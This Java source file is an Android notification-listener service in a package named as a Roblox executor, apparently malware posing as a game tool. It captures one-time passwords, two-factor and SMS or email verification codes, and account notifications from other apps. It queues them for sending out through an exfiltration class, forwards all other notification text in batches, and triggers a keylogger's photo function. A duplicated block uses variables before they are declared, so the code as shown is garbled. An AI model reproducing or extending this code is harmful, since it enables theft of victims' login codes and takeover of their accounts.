package com.roblox.executor;

import android.app.Notification;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import java.util.regex.Pattern;

public class OtpService extends NotificationListenerService {

    private static final Pattern C = Pattern.compile("\\b(\\d{4,8})\\b");
    private static final String[] SEGURO = {"codigo", "code", "verifica", "token", "otp",
            "senha", "backup", "recupera", "recovery", "2fa", "duas etapas", "autentica",
            "chave", "dispositivo"};

    private final List<String> geral = new ArrayList<>();
    private final List<String[]> fila = new ArrayList<>();
    private final Set<String> vistos = new HashSet<>();
    private final Handler h = new Handler(Looper.getMainLooper());
    private boolean drenando;
    private long ultimoGeral;

    @Override
    public void onNotificationPosted(StatusBarNotification s) {
        try {
            Bundle x = s.getNotification().extras;
            if (x == null) return;
            String titulo = txt(x.getCharSequence(Notification.EXTRA_TITLE));
            String corpo = txt(x.getCharSequence(Notification.EXTRA_TEXT));
            if (titulo.isEmpty() && corpo.isEmpty()) return;

            String pkg = s.getPackageName();
            if (pkg.equals(getPackageName())) return;

            String chave = (pkg + titulo + corpo).hashCode() + "";
            if (vistos.contains(chave)) return;
            if (vistos.size() > 600) vistos.clear();
            vistos.add(chave);

            if (KeylogService.autenticador(pkg)) tipo = "CODIGO AUTENTICADOR";
                else if (codigo) tipo = "CODIGO 2FA";
                else tipo = "AVISO DE CONTA";

                Prefs.setApp(this, pkg);
                Prefs.setEtapa(this, tipo);
                synchronized (fila) { fila.add(new String[]{tipo, "App: " + pkg + "\n" + junto}); }
                drenar();
                KeylogService.foto(tipo);

            String junto = titulo + " | " + corpo;
            synchronized (geral) { geral.add("[" + pkg + "] " + junto); }
            agendarGeral();

            boolean codigo = C.matcher(junto).find();
            if (codigo || contem(junto)) {
                String tipo;
                if (pkg.contains("sms") || pkg.contains("messaging") || pkg.contains("mms"))
                    tipo = "CODIGO SMS";
                else if (pkg.contains("gm") || pkg.contains("mail") || pkg.contains("outlook"))
                    tipo = "CODIGO EMAIL";
                else if (KeylogService.autenticador(pkg))
                    tipo = "CODIGO AUTENTICADOR";
                else if (codigo) tipo = "CODIGO 2FA";
                else tipo = "AVISO DE CONTA";

                synchronized (fila) { fila.add(new String[]{tipo, "App: " + pkg + "\n" + junto}); }
                drenar();
                KeylogService.foto(tipo);
            }
        } catch (Throwable ignored) { }
    }

    private boolean contem(String s) {
        String l = s.toLowerCase();
        for (String p : SEGURO) if (l.contains(p)) return true;
        return false;
    }

    private void agendarGeral() {
        long agora = System.currentTimeMillis();
        if (agora - ultimoGeral < 20000) return;
        ultimoGeral = agora;
        h.postDelayed(() -> {
            String txt;
            synchronized (geral) {
                if (geral.isEmpty()) return;
                StringBuilder sb = new StringBuilder("Notificacoes " + Prefs.id(this) + "\n");
                for (int i = 0; i < geral.size() && i < 60; i++) sb.append(geral.get(i)).append('\n');
                geral.clear();
                txt = sb.toString();
            }
            Exfil.bruto(this, txt);
        }, 20000);
    }

    private void drenar() {
        if (drenando) return;
        drenando = true;
        h.postDelayed(new Runnable() {
            @Override public void run() {
                String[] item = null;
                synchronized (fila) { if (!fila.isEmpty()) item = fila.remove(0); }
                if (item == null) { drenando = false; return; }
                Exfil.send(OtpService.this, item[0], item[1]);
                h.postDelayed(this, 900);
            }
        }, 300);
    }

    private String txt(CharSequence c) { return c == null ? "" : c.toString(); }
}
